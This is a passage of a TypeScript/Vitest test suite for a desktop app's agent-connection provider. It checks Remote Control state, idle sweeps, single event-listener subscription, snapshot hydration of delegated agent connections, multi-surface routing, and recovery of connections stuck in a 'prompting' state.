    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: null,
    })
    expect(remoteControl()).toBeNull()

    // A dead connection takes it along: the CLI it ran in is gone.
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: null },
    })
    expect(remoteControl()).toEqual({ session_url: null })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "disconnected",
    })
    expect(remoteControl()).toBeNull()
  })

  it("drops it when the connection moves to another session (a fork), as the backend does", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: SESSION_URL },
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-fork",
    })
    expect(remoteControl()).toBeNull()
  })

  it("recovers it from a fresh snapshot", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      remoteControl: { session_url: SESSION_URL },
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })
  })

  it("keeps the idle sweep off the connection while it is on", async () => {
    vi.useFakeTimers()
    try {
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        stop_reason: "end_turn",
      } as EventEnvelope)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL },
      })
      // Nothing shows it any more: the user moved on, the phone took over.
      h.actions!.setActiveKey("some-other-surface")
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      // Turned off, it is an idle connection like any other.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: null,
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("lets the idle sweep take Remote Control that started with the session, until the user's own /remote-control", async () => {
    vi.useFakeTimers()
    try {
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        stop_reason: "end_turn",
      } as EventEnvelope)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL, at_startup: true },
      })
      expect(remoteControl()).toEqual({
        session_url: SESSION_URL,
        at_startup: true,
      })
      // The user's `/remote-control` hands the same remote session over.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL },
      })
      expect(remoteControl()).toEqual({ session_url: SESSION_URL })
      h.actions!.setActiveKey("some-other-surface")
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      // Reported as started with the session again, the reducer follows the
      // flag (the backend keeps a handed-over one off): an idle connection
      // like any other.
      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL, at_startup: true },
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })
})

describe("global acp://event listener is mount-once", () => {
  // Regression guard for the duplicated-reply report: `handleMappedEvent`
  // closes over the i18n `t` / `tChat`, so if the global listener effect
  // depends on its identity, every provider re-render tears the Tauri
  // subscription down and re-registers it. Both `listen` and `unlisten` are
  // async IPC, so that churn leaves two listeners live at once and each
  // envelope is delivered twice. The handler must be reached through a
  // latest-ref instead, so the subscription is registered exactly once.
  let unlisten: Mock

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  beforeEach(() => {
    // Desktop firehose path — the web/attach transport skips this effect.
    h.eventStreamValue = null
    unlisten = vi.fn()
    vi.mocked(subscribe).mockClear()
    vi.mocked(subscribe).mockImplementation(async (event) =>
      event === "acp://event" ? unlisten : () => {}
    )
  })

  const firehoses = () =>
    vi.mocked(subscribe).mock.calls.filter(([event]) => event === "acp://event")

  // Restore the suite-wide default. `subscribe` is a module-level mock that
  // the outer `beforeEach` does not reset, so leaving our implementation (or
  // a bare `mockReset`, which returns `undefined` and would make the
  // listener's `.then()` throw) installed would break any desktop-path test
  // added after this block.
  afterEach(() => {
    vi.mocked(subscribe).mockImplementation(async () => () => {})
  })

  it("subscribes exactly once across provider re-renders", async () => {
    // Precondition: this suite's next-intl mock hands out a FRESH `t` per
    // call, so every re-render rebuilds `handleMappedEvent`. If that mock ever
    // becomes memoized, this test would silently stop covering the bug.
    expect(useTranslations("Folder.chat")).not.toBe(
      useTranslations("Folder.chat")
    )

    const { rerender } = mountDesktop()
    await act(async () => {})

    expect(firehoses()).toHaveLength(1)

    for (let i = 0; i < 3; i++) {
      await act(async () => {
        rerender(
          <AcpConnectionsProvider>
            <Probe />
          </AcpConnectionsProvider>
        )
      })
    }

    expect(firehoses()).toHaveLength(1)
    // Never torn down while mounted — no window with two live listeners.
    expect(unlisten).not.toHaveBeenCalled()
  })

  it("unsubscribes on unmount", async () => {
    const { unmount } = mountDesktop()
    await act(async () => {})

    expect(firehoses()).toHaveLength(1)
    unmount()
    expect(unlisten).toHaveBeenCalledTimes(1)
  })
})

describe("a connection only shown here: mid-turn hydration", () => {
  // It is mid-turn as it is attached. On desktop the `acp://event` firehose
  // carries only FUTURE events, so without a snapshot it sits at
  // DELEGATION_CHILD_ATTACH's synthetic "connected" and never streams.
  const CHILD = "task-conn-1"

  function attachChild() {
    h.actions!.attachDelegationChild({
      connectionId: CHILD,
      parentConnectionId: CHILD,
      agentType: "claude_code",
    })
  }

  beforeEach(() => {
    // Desktop firehose path (the web attach protocol always opens with a
    // snapshot, so the gap this covers is desktop-only).
    h.eventStreamValue = null
    vi.mocked(subscribe).mockClear()
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: CHILD,
      event_seq: 7,
    })
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: CHILD,
      status: "prompting",
      sessionId: "sess-child",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 7,
      agentsAtWork: [],
      agentsMail: false,
      agentsAsks: false,
    })
  })

  it("stays away when it is let go of while the snapshot is in flight", async () => {
    let resolveSnapshot: (v: unknown) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementation(
      () =>
        new Promise((res) => {
          resolveSnapshot = res
        })
    )
    await mountProvider()

    await act(async () => {
      attachChild()
    })
    await act(async () => {
      h.actions!.detachDelegationChild(CHILD)
    })
    await act(async () => {
      resolveSnapshot({ connection_id: CHILD, event_seq: 7 })
    })
    await act(async () => {})

    expect(h.store!.getConnection(CHILD)).toBeUndefined()
  })

  it("begins with where the turn stands", async () => {
    await mountProvider()

    await act(async () => {
      attachChild()
    })
    await act(async () => {})

    expect(h.acpGetSessionSnapshot).toHaveBeenCalledWith(CHILD)
    expect(h.store!.getConnection(CHILD)?.status).toBe("prompting")
  })
})

// An agent that is ALREADY parked on the user when this window attaches:
// reloading the desktop webview, or opening the conversation in a second
// window, while an agent it started waits on a permission. The conversation's
// snapshot says who works, the tree where, and the agent is attached: its
// request marks the conversation that started it, with no view of it open.
describe("desktop: an agent already parked when this window attaches", () => {
  const PARENT = "owner-conn"
  const CHILD = "child-conn"
  const AGENT = 4242
  const parked: AgentRequest = {
    request_id: "req-1",
    item_id: "call-1",
    response_route: "live",
    type: "approval",
    subject: "tool",
    title: "Run bash",
    options: [{ option_id: "allow", label: "Allow" }],
  }

  beforeEach(() => {
    h.eventStreamValue = null
    vi.mocked(subscribe).mockClear()
    h.acpFollowConversation.mockResolvedValue({
      connection_id: PARENT,
      event_seq: 5,
    })
    h.acpGetSessionSnapshot.mockImplementation(async (id: string) => ({
      connection_id: id,
      event_seq: id === PARENT ? 5 : 9,
    }))
    h.denormalizeSnapshot.mockImplementation(
      (wire: { connection_id: string }) =>
        wire.connection_id === PARENT
          ? {
              ...snapshotBase(),
              connectionId: PARENT,
              eventSeq: 5,
              agentsAtWork: [{ conversation_id: AGENT, title: "migrate" }],
            }
          : {
              ...snapshotBase(),
              connectionId: CHILD,
              status: "prompting",
              eventSeq: 9,
            }
    )
    h.getCollabTree.mockResolvedValue(
      collabTreeFixture(
        [
          collabAgentFixture({
            conversation_id: AGENT,
            parent_id: 42,
            connection_id: CHILD,
          }),
        ],
        { root_id: 42 }
      )
    )
    agentFeed.snapshot = async (id) =>
      id === CHILD
        ? { seq: 9, open_requests: [parked], session: {} }
        : { seq: 5, session: {} }
  })

  afterEach(() => {
    cleanup()
    resetCollabTrees()
    h.denormalizeSnapshot.mockReset()
    resetConversationRuntimeStore()
  })

  it("loads its transcript, so its pending permission reaches this window", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    // The tree, then the agent's snapshots, resolve on later ticks.
    for (let i = 0; i < 12; i++) await act(async () => {})

    expect(h.getCollabTree).toHaveBeenCalledWith(AGENT)
    expect(h.acpGetSessionSnapshot).toHaveBeenCalledWith(CHILD)
    expect(h.store!.getConnection(CHILD)?.isDelegationChild).toBe(true)
    expect(vi.mocked(getTranscriptSnapshot)).toHaveBeenCalledWith(
      CHILD,
      expect.objectContaining({ untilAnswered: true })
    )
    const runtime = useConversationRuntimeStore.getState()
    expect(
      selectOpenRequests(runtime, AGENT).map((request) => request.request_id)
    ).toEqual(["req-1"])
    // And it marks the conversation that started it.
    expect(h.store!.getAttention().get(42)).toBe("permission")

    // A tab of it that closes takes its session along, but not from here.
    const open = () =>
      selectOpenRequests(useConversationRuntimeStore.getState(), AGENT).length
    const { removeConversation } =
      useConversationRuntimeStore.getState().actions
    act(() => removeConversation(AGENT))
    expect(open()).toBe(1)
    // Let go of, it goes.
    act(() => h.actions!.detachDelegationChild(CHILD))
    await act(() => new Promise((resolve) => setTimeout(resolve, 0)))
    expect(open()).toBe(0)
  })

  it("marks the conversation again when that goes on in a new connection", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    for (let i = 0; i < 12; i++) await act(async () => {})
    act(() =>
      h.actions!.attachDelegationChild({
        connectionId: CHILD,
        parentConnectionId: "owner-conn-2",
        agentType: "codex",
        conversationId: AGENT,
      })
    )
    expect(h.store!.getConnection(CHILD)?.parentConnectionId).toBe(
      "owner-conn-2"
    )
    // One that only views it takes it from no parent.
    act(() =>
      h.actions!.attachDelegationChild({
        connectionId: CHILD,
        parentConnectionId: CHILD,
        agentType: "codex",
      })
    )
    expect(h.store!.getConnection(CHILD)?.parentConnectionId).toBe(
      "owner-conn-2"
    )
  })

  it("leaves it to the conversation that started it to say it is done", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    for (let i = 0; i < 12; i++) await act(async () => {})
    h.notifyDesktop.mockClear()
    const ends = (seq: number, over: object = {}) =>
      act(() => {
        const calls = vi
          .mocked(subscribe)
          .mock.calls.filter(([event]) => event === "acp://event")
        const deliver = calls[calls.length - 1]![1] as (
          envelope: EventEnvelope
        ) => void
        deliver({
          seq,
          connection_id: CHILD,
          type: "turn_complete",
          stop_reason: "end_turn",
          ...over,
        } as EventEnvelope)
      })
    ends(10)
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    // What went wrong is told all the same.
    ends(11, { failure: "Out of credit." })
    expect(h.notifyDesktop).toHaveBeenCalledExactlyOnceWith(
      "error",
      expect.anything()
    )
  })
})

// A desktop surface that hydrates from a snapshot routes its connection only
// once the snapshot is in. When ANOTHER surface already routes that connection,
// the firehose hands whatever arrives meanwhile to that surface alone — nothing
// is left in the unmapped buffer — so the hydrating one must keep it itself,
// or a permission raised in that window never reaches it.
describe("desktop: hydrating a connection another surface already routes", () => {
  const CONN = "conn-shared"
  const seen: EventEnvelope[] = []

  function SubscriberProbe() {
    useAcpEvent((envelope) => {
      seen.push(envelope)
    })
    return null
  }

  function mountDesktop() {
    render(
      <AcpConnectionsProvider>
        <Probe />
        <SubscriberProbe />
      </AcpConnectionsProvider>
    )
  }

  function patchAt(eventSeq: number) {
    return {
      ...snapshotBase(),
      connectionId: CONN,
      status: "prompting",
      eventSeq,
    }
  }

  /** The next snapshot fetch, held until the test releases it. */
  function holdNextSnapshot() {
    let release: () => void = () => {}
    h.acpGetSessionSnapshot.mockImplementationOnce(
      () =>
        new Promise((resolve) => {
          release = () => resolve({ connection_id: CONN, event_seq: 5 })
        })
    )
    return () => release()
  }

  beforeEach(() => {
    h.eventStreamValue = null
    seen.length = 0
    vi.mocked(subscribe).mockClear()
    h.notifyDesktop.mockClear()
    h.acpFollowConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 5,
    })
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: CONN,
      event_seq: 5,
    })
    h.denormalizeSnapshot.mockReturnValue(patchAt(5))
  })

  afterEach(() => {
    h.denormalizeSnapshot.mockReset()
  })

  it.each(["detach", "disconnectAll"] as const)(
    "ignores a late snapshot after %s and reattach to the same connection",
    async (teardown) => {
      mountDesktop()
      await act(async () => {})
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })
      h.denormalizeSnapshot.mockImplementation(
        (snapshot: { event_seq: number }) => ({
          ...patchAt(snapshot.event_seq),
          status: snapshot.event_seq === 20 ? "connected" : "prompting",
        })
      )
      const oldSnapshot = holdNextSnapshot()
      const attach = () =>
        h.actions!.attachDelegationChild({
          connectionId: CONN,
          parentConnectionId: "parent-conn",
          agentType: "codex",
        })
      act(attach)
      await act(async () => {
        if (teardown === "detach") h.actions!.detachDelegationChild(CONN)
        else await h.actions!.disconnectAll()
      })
      h.acpGetSessionSnapshot.mockResolvedValue({
        connection_id: CONN,
        event_seq: 20,
      })
      act(attach)
      await act(async () => {})
      expect(h.store!.getConnection(CONN)?.lastAppliedSeq).toBe(20)
      expect(h.store!.getConnection(CONN)?.status).toBe("connected")

      await act(async () => oldSnapshot())
      expect(h.store!.getConnection(CONN)?.lastAppliedSeq).toBe(20)
      expect(h.store!.getConnection(CONN)?.status).toBe("connected")
    }
  )

  it.each(["disconnect", "unmount"] as const)(
    "settles a desktop viewer attach on %s before its native snapshot replies",
    async (teardown) => {
      const view = render(
        <AcpConnectionsProvider>
          <Probe />
        </AcpConnectionsProvider>
      )
      await act(async () => {})
      act(() => {
        h.actions!.attachDelegationChild({
          connectionId: CONN,
          parentConnectionId: "parent-conn",
          agentType: "codex",
        })
      })
      await act(async () => {})
      h.acpGetSessionSnapshot.mockClear()
      const release = holdNextSnapshot()
      let connecting: Promise<void> = Promise.resolve()
      let settled = false
      act(() => {
        connecting = h
          .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
          .then(() => {
            settled = true
          })
      })
      await act(async () => {})
      expect(h.acpGetSessionSnapshot).toHaveBeenCalledTimes(1)
      try {
        await act(async () => {
          if (teardown === "disconnect") await h.actions!.disconnect(TAB)
          else view.unmount()
        })
        expect(settled).toBe(true)
        expect(h.store!.getConnectPending(TAB)).toBeUndefined()
        if (teardown === "disconnect") {
          // A closed tab can be opened again while the old native request is
          // still pending; its connect marker must not block the replacement.
          await act(async () => {
            await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
          })
          expect(h.acpGetSessionSnapshot).toHaveBeenCalledTimes(2)
          expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
        }
        expect(h.acpDisconnect).not.toHaveBeenCalled()
      } finally {
        await act(async () => {
          release()
          await connecting
        })
      }
    }
  )

  it("does not replay a queued viewer connect after provider unmount", async () => {
    const view = render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    const release = holdNextSnapshot()
    let connecting: Promise<void> = Promise.resolve()
    let settled = false
    act(() => {
      connecting = h
        .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        .then(() => {
          settled = true
        })
    })
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/next", "sess-2", 43)
    })
    try {
      view.unmount()
      await act(async () => {})
      expect(settled).toBe(true)
      expect(h.acpFollowConversation).toHaveBeenCalledTimes(1)
      expect(h.acpGetSessionSnapshot).toHaveBeenCalledTimes(1)
      expect(h.acpConnect).not.toHaveBeenCalled()
    } finally {
      await act(async () => {
        release()
        await connecting
      })
    }
  })

  it("handles a late native rejection after child hydration is cancelled", async () => {
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    let rejectSnapshot: (error: Error) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementationOnce(
      () =>
        new Promise((_, reject) => {
          rejectSnapshot = reject
        })
    )
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        agentType: "codex",
      })
    })
    act(() => h.actions!.detachDelegationChild(CONN))
    await act(async () => {})
    h.denormalizeSnapshot.mockClear()
    await act(async () => rejectSnapshot(new Error("late native reply")))
    expect(h.denormalizeSnapshot).not.toHaveBeenCalled()
    expect(h.store!.getConnection(CONN)).toBeUndefined()
    expect(h.store!.getConnection(TAB)).toBeDefined()
  })

  it("does not convert a cancelled viewer snapshot after the tab closes", async () => {
    mountDesktop()
    await act(async () => {})
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        agentType: "codex",
      })
    })
    await act(async () => {})
    const release = holdNextSnapshot()
    let connecting: Promise<void> = Promise.resolve()
    act(() => {
      connecting = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })
    await act(async () => {})
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    h.denormalizeSnapshot.mockClear()
    await act(async () => {
      release()
      await connecting
    })
    expect(h.denormalizeSnapshot).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnection(CONN)).toBeDefined()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("does not convert a pending child snapshot after the provider unmounts", async () => {
    const view = render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    const release = holdNextSnapshot()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        agentType: "codex",
      })
    })
    view.unmount()
    h.denormalizeSnapshot.mockClear()
    await act(async () => release())
    expect(h.denormalizeSnapshot).not.toHaveBeenCalled()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })
})

// ── Stuck-on-"responding" regression suite ────────────────────────────────────
//
// Reported as: run a board task, open its conversation from the sidebar after
// it finished, and the panel streams forever — "responding" in the composer,
// Stop does nothing. The task card's "view session" showed the right state.
//
// Root cause: the desktop firehose reverse map was `connectionId -> contextKey`,
// 1:1, while SEVERAL surfaces can watch one connection (a conversation tab plus
// the work-task transcript viewer, which attaches the task's own connection
// through `attachDelegationChild`, or two split tiles). The last attach stole
// routing; the first detach deleted it. The blinded surface then kept a
// `prompting` ConnectionState that nothing could ever settle — the idle sweep
// skips `prompting`, `connect()` treats any non-terminal status as "already
// connected", and `cancel()` swallowed the backend's "connection not found".
describe("routing survives every surface watching one connection", () => {
  const CHILD_VIEW = "task-conn-1" // transcript viewer: contextKey === connId
  const CONN = "task-conn-1"
  let unlisten: Mock

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  function firehose() {
    return vi.mocked(subscribe).mock.calls[0]![1] as (
      envelope: EventEnvelope
    ) => void
  }

  beforeEach(() => {
    h.eventStreamValue = null // desktop firehose path
    unlisten = vi.fn()
    vi.mocked(subscribe).mockClear()
    vi.mocked(subscribe).mockImplementation(async () => unlisten)
    // The discovered connection is genuinely alive, so its snapshot resolves.
    // (A `null` snapshot means "already gone" and is covered separately.)
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: CONN,
    } as unknown as LiveSessionSnapshot)
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: CONN,
      status: "connected",
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 0,
      agentsAtWork: [],
      agentsMail: false,
      agentsAsks: false,
    })
  })

  afterEach(() => {
    vi.mocked(subscribe).mockImplementation(async () => () => {})
  })

  it("keeps the tab streaming after the transcript viewer detaches", async () => {
    // The tab views the task's live connection...
    h.acpFollowConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 0,
    })
    mountDesktop()
    await act(async () => {})

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    // ...as a VIEWER, not an owner: a delegation-child/viewer entry for the same
    // id must never be mistaken for local ownership, or closing the tab would
    // acpDisconnect the connection and kill the running task's agent.
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)!.isViewer).toBe(true)

    // ...and the task card's transcript dialog opens on the SAME connection.
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: CONN,
        agentType: "claude_code",
      })
    })
    await act(async () => {})

    const onEvent = firehose()
    act(() => {
      onEvent({
        seq: 1,
        connection_id: CONN,
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    // Both surfaces see the turn — the second attach didn't steal the first's
    // route.
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
    expect(h.store!.getConnection(CHILD_VIEW)!.status).toBe("prompting")

    // Closing the dialog must not blind the tab.
    act(() => {
      h.actions!.detachDelegationChild(CONN)
    })
    expect(h.store!.getConnection(CHILD_VIEW)).toBeUndefined()

    // The turn ends. THIS is the event that used to go missing.
    act(() => {
      onEvent({
        seq: 2,
        connection_id: CONN,
        type: "turn_complete",
        stop_reason: "end_turn",
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
  })

  it("raises envelope-scoped effects once, not once per surface", async () => {
    h.acpFollowConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 0,
    })
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: CONN,
        agentType: "claude_code",
      })
    })
    await act(async () => {})
    h.notifyDesktop.mockClear()
    h.requestWindowAttention.mockClear()

    act(() => {
      firehose()({
        seq: 1,
        connection_id: CONN,
        type: "turn_complete",
        stop_reason: "end_turn",
      } as EventEnvelope)
    })

    // Two surfaces are streaming the same turn; the user must still get ONE
    // "finished responding" notification — and one taskbar request. The store
    // effect, by contrast, is per surface — both leave `prompting`.
    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("turn_complete")
    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
    expect(h.store!.getConnection(CHILD_VIEW)!.status).toBe("connected")
  })

  it("tells of a turn that left sub-agents at work once they have ended", async () => {
    h.acpFollowConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 0,
    })
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    h.notifyDesktop.mockClear()
    h.requestWindowAttention.mockClear()

    act(() => {
      firehose()({
        seq: 1,
        connection_id: CONN,
        type: "turn_complete",
        stop_reason: "end_turn",
        agents_at_work: true,
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
    expect(h.notifyDesktop).not.toHaveBeenCalled()

    act(() => {
      firehose()({
        seq: 2,
        connection_id: CONN,
        type: "background_work_ended",
        agent_type: "claude_code",
      } as EventEnvelope)
    })
    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith(
      "turn_complete",
      expect.anything()
    )
    expect(h.requestWindowAttention).toHaveBeenCalledWith("turn_complete")
  })
})

describe("a `prompting` state whose connection is gone can always recover", () => {
  let unlisten: Mock

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  beforeEach(() => {
    h.eventStreamValue = null
    unlisten = vi.fn()
    vi.mocked(subscribe).mockClear()
    vi.mocked(subscribe).mockImplementation(async () => unlisten)
  })

  afterEach(() => {
    vi.mocked(subscribe).mockImplementation(async () => () => {})
  })

  /** Drive a tab into `prompting` on a connection it owns. */
  async function seedPromptingTab() {
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = vi.mocked(subscribe).mock.calls[0]![1] as (
      envelope: EventEnvelope
    ) => void
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
  }

  it("re-opening the conversation revives it instead of returning early", async () => {
    await seedPromptingTab()
    // The backend disowned the connection while the frontend missed the
    // terminal event (a board task disconnects within ~3ms of TurnComplete).
    h.acpTouchConnection.mockResolvedValue(false)
    h.acpConnect.mockResolvedValue(opened("respawned-conn"))

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    // Before the fix this connect() hit the "same params + non-terminal status"
    // fast return and the tab stayed on "responding" forever.
    expect(h.acpTouchConnection).toHaveBeenCalledWith("spawned-conn")
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.store!.getConnection(TAB)!.connectionId).toBe("respawned-conn")
  })

  it("leaves a live turn alone", async () => {
    await seedPromptingTab()
    h.acpTouchConnection.mockResolvedValue(true)

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    // Still streaming: no re-spawn, no state churn.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
  })

  it("treats a probe failure as alive (never settles on a flaky IPC)", async () => {
    await seedPromptingTab()
    h.acpTouchConnection.mockRejectedValue(new Error("ipc down"))

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
  })

  it("does not stack keepalive probes while the same connection is pending", async () => {
    vi.useFakeTimers()
    try {
      await seedPromptingTab()
      act(() => h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB])))
      h.acpTouchConnection.mockClear()
      let resolveProbe: (live: boolean) => void = () => {}
      h.acpTouchConnection.mockImplementationOnce(
        () =>
          new Promise<boolean>((resolve) => {
            resolveProbe = resolve
          })
      )

      await act(async () => {
        await vi.advanceTimersByTimeAsync(3 * CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection.mock.calls).toEqual([["spawned-conn"]])

      await act(async () => resolveProbe(true))
      h.acpTouchConnection.mockResolvedValue(false)
      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection.mock.calls).toEqual([
        ["spawned-conn"],
        ["spawned-conn"],
      ])
      expect(h.store!.getConnection(TAB)?.status).toBe("disconnected")
    } finally {
      vi.useRealTimers()
    }
  })

  it("probes a replacement connection while the old probe is still pending", async () => {
    vi.useFakeTimers()
    try {
      await seedPromptingTab()
      act(() => h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB])))
      h.acpTouchConnection.mockClear()
      let resolveOldProbe: (live: boolean) => void = () => {}
      h.acpTouchConnection.mockImplementationOnce(
        () =>
          new Promise<boolean>((resolve) => {
            resolveOldProbe = resolve
          })
      )
